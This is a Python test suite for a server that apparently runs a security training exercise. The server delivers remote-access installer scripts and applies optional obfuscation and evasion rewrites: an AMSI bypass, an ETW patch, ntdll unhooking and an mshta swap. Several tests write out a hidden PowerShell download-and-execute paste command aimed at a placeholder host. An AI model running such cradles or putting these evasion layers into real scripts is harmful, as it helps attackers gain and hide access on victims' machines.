import base64
import os
from pathlib import Path
import re
import tempfile
import threading
from urllib.request import urlopen, Request
from http.server import ThreadingHTTPServer
import json
import unittest
from unittest.mock import patch

from facilitator import prepare, server


class FacilitatorTests(unittest.TestCase):
    def test_dashboard_serves_theme_and_mascot(self):
        httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
        thread = threading.Thread(target=httpd.serve_forever, daemon=True)
        thread.start()
        try:
            base = f'http://127.0.0.1:{httpd.server_port}'
            with urlopen(base + '/') as response:
                page = response.read().decode()
            self.assertIn('href="/favicon.png"', page)
            self.assertIn('href="/theme.css"', page)
            with urlopen(base + '/theme.css') as response:
                self.assertEqual(response.headers.get_content_type(), 'text/css')
                self.assertIn(b'.participant-link', response.read())
            with urlopen(base + '/mascot.png') as response:
                self.assertEqual(response.headers.get_content_type(), 'image/png')
                self.assertEqual(response.read(8), b'\x89PNG\r\n\x1a\n')
            with urlopen(base + '/favicon.png') as response:
                self.assertEqual(response.headers.get_content_type(), 'image/png')
                self.assertEqual(response.read(8), b'\x89PNG\r\n\x1a\n')
        finally:
            httpd.shutdown()
            httpd.server_close()

    def test_beacon_parser_ignores_other_requests(self):
        self.assertIsNone(server.parse_event('GET /ttx/ HTTP/1.1'))
        line = '1.2.3.4 - [26/Oct/2026:14:33:23 +0000] "GET /beacon?s=stage1-start&h=WIN-LAB1&u=Administrator HTTP/1.1" 404 153 "PowerShell"'
        self.assertEqual(server.parse_event(line), {
            'time': '2026-10-26T14:33:23+00:00',
            'stage': 'stage1-start', 'host': 'WIN-LAB1', 'user': 'Administrator',
        })

    def test_dashboard_api_reads_beacons_and_exports_csv(self):
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            log = root / 'access.log'
            log.write_text('1.2.3.4 - [26/Oct/2026:14:33:23 +0000] "GET /beacon?s=stage1-start&h=WIN-LAB1&u=Administrator HTTP/1.1" 404 153 "PowerShell"\n')
            with patch.object(server, 'ROOT', root), patch.object(server, 'ACCESS_LOG', log):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    with urlopen(base + '/api/events') as response:
                        data = json.load(response)
                    self.assertEqual(data[0]['stage'], 'stage1-start')
                    with urlopen(base + '/api/export.csv') as response:
                        csv_text = response.read().decode()
                    self.assertIn('WIN-LAB1', csv_text)
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_served_copy_keeps_source_unchanged(self):
        source = Path(__file__).resolve().parents[1] / 'ttx/rmm'
        original = (source / 'rustdesk/install.ps1').read_bytes()
        with tempfile.TemporaryDirectory() as temporary:
            destination = Path(temporary) / 'served'
            with patch.object(prepare, 'SOURCE', source), patch.object(prepare, 'DEST', destination), patch.dict(os.environ, {'RMM_TOOL': 'rustdesk', 'RUSTDESK_PASSWORD': "test'pass"}):
                prepare.main()
            self.assertEqual((source / 'rustdesk/install.ps1').read_bytes(), original)
            self.assertIn("$Password     = 'test''pass'", (destination / 'rustdesk/install.ps1').read_text())

    def test_tools_api_discovers_manifests(self):
        """GET /api/tools returns the available RMM modules from manifests."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            # Set up a minimal rmm structure with two tools
            for tool_id, name in [('alpha', 'Alpha Tool'), ('beta', 'Beta Tool')]:
                tool_dir = root / 'rmm' / tool_id
                tool_dir.mkdir(parents=True)
                (tool_dir / 'manifest').write_text(
                    f'TOOL_ID={tool_id}\nDISPLAY_NAME="{name}"\nPAYLOAD_FILE=payload.bin\n'
                )
                (tool_dir / 'payload.bin').write_bytes(b'\x00')
            with patch.object(server, 'ROOT', root):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    with urlopen(base + '/api/tools') as response:
                        tools = json.load(response)
                    ids = [t['id'] for t in tools]
                    self.assertIn('alpha', ids)
                    self.assertIn('beta', ids)
                    alpha = next(t for t in tools if t['id'] == 'alpha')
                    self.assertTrue(alpha['payload_present'])
                    self.assertEqual(alpha['name'], 'Alpha Tool')
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_status_includes_tool_id(self):
        """GET /api/status includes the tool_id field for the UI selector."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            (root / '.active-rmm').write_text('rustdesk (RustDesk Host)')
            rmm_dir = root / 'rmm' / 'rustdesk'
            rmm_dir.mkdir(parents=True)
            (rmm_dir / 'manifest').write_text('TOOL_ID=rustdesk\nPAYLOAD_FILE=rustdesk-host.exe\n')
            with patch.object(server, 'ROOT', root):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    with urlopen(base + '/api/status') as response:
                        data = json.load(response)
                    self.assertEqual(data['tool_id'], 'rustdesk')
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_switch_rmm_rejects_unknown_tool(self):
        """POST /api/switch-rmm returns an error for an unknown tool id."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            # One valid tool so available_tools() returns something
            tool_dir = root / 'rmm' / 'alpha'
            tool_dir.mkdir(parents=True)
            (tool_dir / 'manifest').write_text('TOOL_ID=alpha\nDISPLAY_NAME="Alpha"\n')
            with patch.object(server, 'ROOT', root):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'tool': 'nonexistent'}).encode()
                    req = Request(base + '/api/switch-rmm', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertFalse(data['ok'])
                    self.assertIn('nonexistent', data['error'])
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_credentials_api_returns_active_tool_secrets(self):
        """GET /api/credentials returns masked-ready credential fields."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            (root / '.active-rmm').write_text('rustdesk (RustDesk Host)')
            rmm_dir = root / 'rmm' / 'rustdesk'
            rmm_dir.mkdir(parents=True)
            (rmm_dir / 'manifest').write_text('TOOL_ID=rustdesk\nPAYLOAD_FILE=rustdesk-host.exe\n')
            with patch.object(server, 'ROOT', root), patch.dict(os.environ, {'RUSTDESK_PASSWORD': 'hunter2'}):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    with urlopen(base + '/api/credentials') as response:
                        data = json.load(response)
                    self.assertEqual(data['tool_id'], 'rustdesk')
                    self.assertEqual(len(data['fields']), 1)
                    self.assertEqual(data['fields'][0]['label'], 'Unattended password')
                    self.assertEqual(data['fields'][0]['value'], 'hunter2')
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_difficulty_hard_strips_comments(self):
        """POST /api/difficulty mode=hard strips comments and mode=normal restores them."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = "# This is a comment\n$Tool = 'alpha'\n# Another comment\nBeacon 'test'\n"
            (script_dir / 'install.ps1').write_text(original)
            with patch.object(server, 'ROOT', root), patch.object(server, '_difficulty', 'normal'):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    # Enable hard mode
                    body = json.dumps({'mode': 'hard'}).encode()
                    req = Request(base + '/api/difficulty', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    self.assertEqual(data['mode'], 'hard')
                    stripped = (script_dir / 'install.ps1').read_text()
                    self.assertNotIn('# This is a comment', stripped)
                    self.assertIn("$Tool = 'alpha'", stripped)
                    # Revert to normal
                    body = json.dumps({'mode': 'normal'}).encode()
                    req = Request(base + '/api/difficulty', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertEqual(data['mode'], 'normal')
                    restored = (script_dir / 'install.ps1').read_text()
                    self.assertEqual(restored, original)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._difficulty = 'normal'

    def test_difficulty_extra_hard_obfuscates(self):
        """POST /api/difficulty mode=extra-hard produces GZip+Base64 obfuscated scripts."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = "# Comment\n$Tool = 'alpha'\nBeacon 'test'\n"
            (script_dir / 'install.ps1').write_text(original)
            with patch.object(server, 'ROOT', root), patch.object(server, '_difficulty', 'normal'):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'mode': 'extra-hard'}).encode()
                    req = Request(base + '/api/difficulty', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertEqual(data['mode'], 'extra-hard')
                    obfuscated = (script_dir / 'install.ps1').read_text()
                    self.assertNotIn('# Comment', obfuscated)
                    self.assertNotIn("$Tool = 'alpha'", obfuscated)
                    self.assertIn('FromBase64String', obfuscated)
                    self.assertIn('GZipStream', obfuscated)
                    self.assertIn('Invoke-Expression', obfuscated)
                    # Revert to normal
                    body = json.dumps({'mode': 'normal'}).encode()
                    req = Request(base + '/api/difficulty', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    self.assertEqual((script_dir / 'install.ps1').read_text(), original)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._difficulty = 'normal'

    def test_config_api_reads_and_writes_env(self):
        """GET /api/config returns vars; POST /api/config updates env and returns ok."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            with patch.object(server, 'ROOT', root), \
                 patch.dict(os.environ, {'RUSTDESK_PASSWORD': 'old', 'BEACONATOR_SERVER': ''}):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    # GET returns all config vars
                    with urlopen(base + '/api/config') as response:
                        data = json.load(response)
                    envs = {v['env'] for v in data}
                    self.assertIn('RUSTDESK_PASSWORD', envs)
                    self.assertIn('BEACONATOR_SERVER', envs)
                    pw = next(v for v in data if v['env'] == 'RUSTDESK_PASSWORD')
                    self.assertEqual(pw['value'], 'old')
                    # POST rejects unknown keys
                    body = json.dumps({'BOGUS_KEY': 'x'}).encode()
                    req = Request(base + '/api/config', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertFalse(data['ok'])
                    self.assertIn('Unknown', data['error'])
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_evasion_standard_transforms(self):
        """POST /api/evasion level=standard adds AMSI bypass and replaces WebClient."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = (
                '$Url = "$Base/rmm/alpha/payload.exe"\n'
                '$File  = "$env:PUBLIC\\payload.exe"\n'
                'Invoke-WebRequest -Uri $Url -OutFile $File -UseBasicParsing\n'
                'Start-Process $File\n'
            )
            (script_dir / 'install.ps1').write_text(original)
            saved = dict(server._evasion_flags)
            with patch.object(server, 'ROOT', root), \
                 patch.object(server, '_difficulty', 'normal'):
                server._evasion_flags = {'amsi': False, 'etw': False, 'cradle': False, 'strings': False}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'level': 'standard'}).encode()
                    req = Request(base + '/api/evasion', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    self.assertEqual(data['level'], 'standard')
                    self.assertTrue(data['flags']['amsi'])
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertIn('msiInit', result)
                    self.assertIn('Net.WebClient', result)
                    self.assertNotIn('Invoke-WebRequest', result)
                    self.assertIn('WindowsServices', result)
                    self.assertNotIn('$env:PUBLIC', result)
                    # Revert
                    body = json.dumps({'level': 'off'}).encode()
                    req = Request(base + '/api/evasion', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    self.assertEqual((script_dir / 'install.ps1').read_text(), original)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._evasion_flags = saved

    def test_evasion_replaces_execution_policy_and_adds_tls(self):
        """Evasion replaces -ExecutionPolicy Bypass with -ep Bypass and adds TLS 1.2."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = (
                '$Url = "$Base/rmm/alpha/payload.exe"\n'
                '$File  = "$env:PUBLIC\\payload.exe"\n'
                'Invoke-WebRequest -Uri $Url -OutFile $File -UseBasicParsing\n'
                'Start-Process powershell.exe -ArgumentList "-ExecutionPolicy Bypass -File $File"\n'
            )
            (script_dir / 'install.ps1').write_text(original)
            saved = dict(server._evasion_flags)
            with patch.object(server, 'ROOT', root), \
                 patch.object(server, '_difficulty', 'normal'):
                server._evasion_flags = {'amsi': False, 'etw': False, 'cradle': False, 'strings': False}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'level': 'standard'}).encode()
                    req = Request(base + '/api/evasion', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertIn('-ep Bypass', result)
                    self.assertNotIn('-ExecutionPolicy Bypass', result)
                    self.assertIn('Tls12', result)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._evasion_flags = saved

    def test_evasion_full_adds_jitter_and_etw(self):
        """POST /api/evasion level=full adds jitter and ETW patch."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = '$Tool = "alpha"\nBeacon "test"\n'
            (script_dir / 'install.ps1').write_text(original)
            saved = dict(server._evasion_flags)
            with patch.object(server, 'ROOT', root), \
                 patch.object(server, '_difficulty', 'normal'):
                server._evasion_flags = {'amsi': False, 'etw': False, 'cradle': False, 'strings': False}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'level': 'full'}).encode()
                    req = Request(base + '/api/evasion', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertIn('Start-Sleep', result)
                    self.assertIn('PSEtwLogProvider', result)
                    self.assertIn('msiInit', result)
                    self.assertIn('$Tool = "alpha"', result)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._evasion_flags = saved

    def test_evasion_plus_difficulty_compose(self):
        """Evasion header stays outside obfuscated blob in extra-hard mode."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = (
                '# Comment\n'
                '$Url = "$Base/rmm/alpha/p.exe"\n'
                '$File  = "$env:PUBLIC\\p.exe"\n'
                'Invoke-WebRequest -Uri $Url -OutFile $File -UseBasicParsing\n'
            )
            (script_dir / 'install.ps1').write_text(original)
            saved = dict(server._evasion_flags)
            with patch.object(server, 'ROOT', root), \
                 patch.object(server, '_difficulty', 'normal'):
                server._evasion_flags = {'amsi': False, 'etw': False, 'cradle': False, 'strings': False}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    for route, payload in [
                        ('/api/evasion', {'level': 'standard'}),
                        ('/api/difficulty', {'mode': 'extra-hard'}),
                    ]:
                        body = json.dumps(payload).encode()
                        req = Request(base + route, data=body,
                                      headers={'Content-Type': 'application/json'})
                        with urlopen(req) as response:
                            json.load(response)
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertIn('msiInit', result)
                    self.assertIn('GZipStream', result)
                    self.assertIn('Invoke-Expression', result)
                    self.assertNotIn('# Comment', result)
                    self.assertNotIn('Invoke-WebRequest', result)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._evasion_flags = saved
                    server._difficulty = 'normal'

    def test_evasion_modifies_clipboard_cradle(self):
        """Toggling evasion rewrites the PAYLOAD_COMMAND in the participant index.html."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            (script_dir / 'install.ps1').write_text('$Tool = "alpha"\n')
            saved = dict(server._evasion_flags)
            with patch.object(server, 'ROOT', root), \
                 patch.object(server, '_difficulty', 'normal'):
                server._evasion_flags = {'amsi': False, 'etw': False, 'cradle': False, 'strings': False}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    # Enable standard evasion (amsi only)
                    body = json.dumps({'level': 'standard'}).encode()
                    req = Request(base + '/api/evasion', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    html = (root / 'index.html').read_text()
                    # Standard evasion uses -enc to avoid interpolation
                    self.assertIn('-enc ', html)
                    self.assertNotIn('iwr ', html)
                    # Decode the base64 payload and verify AMSI bypass cradle
                    enc_m = re.search(r'-enc\s+([A-Za-z0-9+/=]+)', html)
                    self.assertIsNotNone(enc_m)
                    decoded = base64.b64decode(enc_m.group(1)).decode('utf-16-le')
                    self.assertIn('msiInit', decoded)
                    self.assertIn('Net.WebClient', decoded)
                    self.assertIn('test.example.com', decoded)
                    # Switch to full — adds ETW patch + cradle obfuscation
                    body = json.dumps({'level': 'full'}).encode()
                    req = Request(base + '/api/evasion', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    html = (root / 'index.html').read_text()
                    self.assertIn('-enc ', html)
                    # Literals should not appear in raw HTML
                    self.assertNotIn('IEX(', html)
                    self.assertNotIn('PSEtwLogProvider', html)
                    # Decode and verify full evasion content
                    enc_m = re.search(r'-enc\s+([A-Za-z0-9+/=]+)', html)
                    decoded = base64.b64decode(enc_m.group(1)).decode('utf-16-le')
                    self.assertIn('PSEtwLogProvider', decoded)
                    self.assertIn('scriptblock', decoded)
                    # Revert to off — restores original iwr format
                    body = json.dumps({'level': 'off'}).encode()
                    req = Request(base + '/api/evasion', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    html = (root / 'index.html').read_text()
                    self.assertIn('iwr ', html)
                    self.assertNotIn('msiInit', html)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._evasion_flags = saved

    def test_evasion_granular_flags(self):
        """POST /api/evasion with flags toggles individual techniques."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = '$Tool = "alpha"\nStart-Process $File\n'
            (script_dir / 'install.ps1').write_text(original)
            saved = dict(server._evasion_flags)
            with patch.object(server, 'ROOT', root), \
                 patch.object(server, '_difficulty', 'normal'):
                server._evasion_flags = {'amsi': False, 'etw': False, 'cradle': False, 'strings': False}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    # Enable only strings
                    body = json.dumps({'flags': {'strings': True}}).encode()
                    req = Request(base + '/api/evasion', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    self.assertEqual(data['level'], 'custom')
                    self.assertTrue(data['flags']['strings'])
                    self.assertFalse(data['flags']['amsi'])
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertNotIn('Start-Process', result)
                    self.assertIn("& ('{0}{1}'-f'Start-Proc','ess')", result)
                    # Revert
                    body = json.dumps({'level': 'off'}).encode()
                    req = Request(base + '/api/evasion', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    self.assertEqual((script_dir / 'install.ps1').read_text(), original)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._evasion_flags = saved

    def test_evasion_cradle_obfuscation(self):
        """Cradle flag breaks IEX and Net.WebClient patterns in the clipboard command."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            (script_dir / 'install.ps1').write_text('$Tool = "alpha"\n')
            saved = dict(server._evasion_flags)
            with patch.object(server, 'ROOT', root), \
                 patch.object(server, '_difficulty', 'normal'):
                server._evasion_flags = {'amsi': False, 'etw': False, 'cradle': False, 'strings': False}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    # Enable only cradle obfuscation
                    body = json.dumps({'flags': {'cradle': True}}).encode()
                    req = Request(base + '/api/evasion', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    html = (root / 'index.html').read_text()
                    # Evasion cradles use -enc to avoid interpolation issues
                    self.assertIn('-enc ', html)
                    # Literals should not appear in the raw HTML
                    self.assertNotIn('IEX(', html)
                    self.assertNotIn('Net.WebClient', html)
                    self.assertNotIn('DownloadString', html)
                    # Decode the base64 payload and verify the obfuscated content
                    enc_m = re.search(r'-enc\s+([A-Za-z0-9+/=]+)', html)
                    self.assertIsNotNone(enc_m)
                    decoded = base64.b64decode(enc_m.group(1)).decode('utf-16-le')
                    self.assertIn('test.example.com', decoded)
                    self.assertIn('scriptblock', decoded)
                    self.assertIn("'Net.Web','Client'", decoded)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._evasion_flags = saved

    def test_weaponization_unhook_adds_header(self):
        """POST /api/weaponization unhook=true prepends the ntdll restore routine."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = '$Tool = "alpha"\nBeacon "test"\n'
            (script_dir / 'install.ps1').write_text(original)
            saved_ev = dict(server._evasion_flags)
            saved_wp = dict(server._weapon_flags)
            with patch.object(server, 'ROOT', root), \
                 patch.object(server, '_difficulty', 'normal'):
                server._evasion_flags = {'amsi': False, 'etw': False, 'cradle': False, 'strings': False}
                server._weapon_flags = {'unhook': False, 'mitigation': False, 'lolbin': False}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'unhook': True}}).encode()
                    req = Request(base + '/api/weaponization', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    self.assertTrue(data['flags']['unhook'])
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertIn('Restore-Ntdll', result)
                    self.assertIn('NtdllPatch', result)
                    self.assertIn('VirtualProtect', result)
                    # Body is untouched; header rides on top
                    self.assertIn('$Tool = "alpha"', result)
                    # Revert
                    body = json.dumps({'flags': {'unhook': False}}).encode()
                    req = Request(base + '/api/weaponization', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    self.assertEqual((script_dir / 'install.ps1').read_text(), original)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._evasion_flags = saved_ev
                    server._weapon_flags = saved_wp

    def test_weaponization_mitigation_rewrites_launches(self):
        """POST /api/weaponization mitigation=true rewrites PowerShell child launches."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = (
                '$Tool = "alpha"\n'
                'Start-Process \'powershell.exe\' -WindowStyle Hidden -ArgumentList "-File x"\n'
                'Start-Process powershell.exe -ArgumentList $BArgs -WindowStyle Hidden\n'
            )
            (script_dir / 'install.ps1').write_text(original)
            saved_ev = dict(server._evasion_flags)
            saved_wp = dict(server._weapon_flags)
            with patch.object(server, 'ROOT', root), \
                 patch.object(server, '_difficulty', 'normal'):
                server._evasion_flags = {'amsi': False, 'etw': False, 'cradle': False, 'strings': False}
                server._weapon_flags = {'unhook': False, 'mitigation': False, 'lolbin': False}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'mitigation': True}}).encode()
                    req = Request(base + '/api/weaponization', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    result = (script_dir / 'install.ps1').read_text()
                    # Header carries the protected launcher
                    self.assertIn('Start-ProtectedProcess', result)
                    self.assertIn('ProtectedLaunch', result)
                    self.assertIn('BLOCK_NON_MICROSOFT_BINARIES', result)
                    # Both launch forms are rewritten (quoted args stay intact)
                    self.assertIn('Start-ProtectedProcess \'powershell.exe\' "-File x"', result)
                    self.assertIn("Start-ProtectedProcess 'powershell.exe' $BArgs", result)
                    self.assertNotIn("Start-Process 'powershell.exe'", result)
                    self.assertNotIn('Start-Process powershell.exe', result)
                    # Revert
                    body = json.dumps({'flags': {'mitigation': False}}).encode()
                    req = Request(base + '/api/weaponization', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    self.assertEqual((script_dir / 'install.ps1').read_text(), original)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._evasion_flags = saved_ev
                    server._weapon_flags = saved_wp

    def test_weaponization_lolbin_creates_hta(self):
        """POST /api/weaponization lolbin=true serves stage1.hta and swaps the cradle to mshta."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            (script_dir / 'install.ps1').write_text('$Tool = "alpha"\n')
            saved_ev = dict(server._evasion_flags)
            saved_wp = dict(server._weapon_flags)
            with patch.object(server, 'ROOT', root), \
                 patch.object(server, '_difficulty', 'normal'):
                server._evasion_flags = {'amsi': False, 'etw': False, 'cradle': False, 'strings': False}
                server._weapon_flags = {'unhook': False, 'mitigation': False, 'lolbin': False}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'lolbin': True}}).encode()
                    req = Request(base + '/api/weaponization', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    # Clipboard command becomes mshta
                    html = (root / 'index.html').read_text()
                    self.assertIn('mshta http://test.example.com/ttx/stage1.hta', html)
                    self.assertNotIn('powershell -w hidden', html)
                    # stage1.hta is served with a VBScript wrapper
                    hta = (root / 'stage1.hta').read_text()
                    self.assertIn('WScript.Shell', hta)
                    self.assertIn('http://test.example.com/ttx/stage1.ps1', hta)
                    # Revert — HTA removed, powershell cradle restored
                    body = json.dumps({'flags': {'lolbin': False}}).encode()
                    req = Request(base + '/api/weaponization', data=body,
